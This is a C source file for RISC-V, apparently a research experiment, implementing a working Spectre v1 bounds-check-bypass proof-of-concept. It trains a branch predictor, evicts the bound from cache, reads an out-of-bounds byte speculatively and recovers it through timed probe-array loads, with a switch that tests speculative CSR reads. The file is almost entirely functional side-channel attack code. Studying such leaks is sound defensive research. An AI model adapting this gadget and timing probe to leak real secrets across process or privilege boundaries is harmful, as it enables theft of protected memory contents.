#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>

/* CSRMODE: 0=none 1=fcsr 2=fflags 3=frm 4=cycle(counter, contrast) */
#ifndef CSRMODE
#define CSRMODE 0
#endif

static inline uint64_t rdcycle(void){ uint64_t x; asm volatile("rdcycle %0":"=r"(x)); return x; }

#define STRIDE 4096
#define NLINE  256
static uint8_t probe[NLINE*STRIDE];

#define FLUSHSZ (4*1024*1024)
static uint8_t flushbuf[FLUSHSZ];
#define CONDFLUSHSZ (512*1024)

/* branch bound lives inside flushbuf so condflush evicts it -> wide spec window */
static volatile size_t *condp = (volatile size_t*)&flushbuf[0];

static uint8_t data[8192];   /* data[0..15] act as in-bounds; data[MAL_OFF]=V */
#define MAL_OFF 4096

volatile uint64_t sink;
volatile uint64_t csrsink;

static void bigflush(void){
  volatile uint64_t s=0;
  for(int i=0;i<FLUSHSZ;i+=64) s+=flushbuf[i];
  sink+=s;
}
static void condflush(void){
  volatile uint64_t s=0;
  for(int i=0;i<CONDFLUSHSZ;i+=64) s+=flushbuf[i];
  sink+=s;
}
static inline uint64_t timed_load(volatile uint8_t *p){
  uint64_t t0,t1; uint8_t v;
  asm volatile("fence");
  t0=rdcycle(); v=*p; asm volatile("fence"); t1=rdcycle();
  sink+=v; return t1-t0;
}

static inline void gadget(size_t x){
  if(x < *condp){                      /* trained-taken; mispredicts for x=MAL_OFF */
    uint8_t val = data[x];             /* speculative secret read */
#if CSRMODE==1
    uint64_t cs; asm volatile("csrr %0, fcsr"  :"=r"(cs)::"memory"); csrsink+=cs;
#elif CSRMODE==2
    uint64_t cs; asm volatile("csrr %0, fflags":"=r"(cs)::"memory"); csrsink+=cs;
#elif CSRMODE==3
    uint64_t cs; asm volatile("csrr %0, frm"   :"=r"(cs)::"memory"); csrsink+=cs;
#elif CSRMODE==4
    uint64_t cs; asm volatile("csrr %0, cycle" :"=r"(cs)::"memory"); csrsink+=cs;
#endif
    sink += probe[(size_t)val * STRIDE];   /* transmit load (wrong-path) */
  }
}

int main(int argc,char**argv){
  int V      = argc>1?atoi(argv[1]):42;
  int CTRL   = argc>2?atoi(argv[2]):180;
  int NTRIAL = argc>3?atoi(argv[3]):60;
  int THRESH = argc>4?atoi(argv[4]):90;

  memset(flushbuf,1,sizeof flushbuf);
  memset(probe,1,sizeof probe);
  memset(data,0,sizeof data);
  *condp = 16;
  data[MAL_OFF]=(uint8_t)V;

  uint64_t fc; asm volatile("csrr %0, fcsr":"=r"(fc)::"memory");
  printf("csrmode=%d fcsr_arch=%llu V=%d CTRL=%d NTRIAL=%d THRESH=%d\n",
         CSRMODE,(unsigned long long)fc,V,CTRL,NTRIAL,THRESH);

  int hitV=0, hitC=0; long sumV=0,sumC=0;
  for(int t=0;t<NTRIAL;t++){
    bigflush();
    for(int j=29;j>=0;j--){
      condflush();
      int attack = (j%5==0);
      size_t x = attack ? (size_t)MAL_OFF : (size_t)(j & 15);
      gadget(x);
    }
    uint64_t lv=timed_load(&probe[V*STRIDE]);
    uint64_t lc=timed_load(&probe[CTRL*STRIDE]);
    sumV+=lv; sumC+=lc;
    if(lv<THRESH) hitV++;
    if(lc<THRESH) hitC++;
  }
  printf("RESULT csrmode=%d hitV=%d/%d hitC=%d/%d avgLatV=%ld avgLatC=%ld\n",
         CSRMODE,hitV,NTRIAL,hitC,NTRIAL,sumV/NTRIAL,sumC/NTRIAL);
  return 0;
}
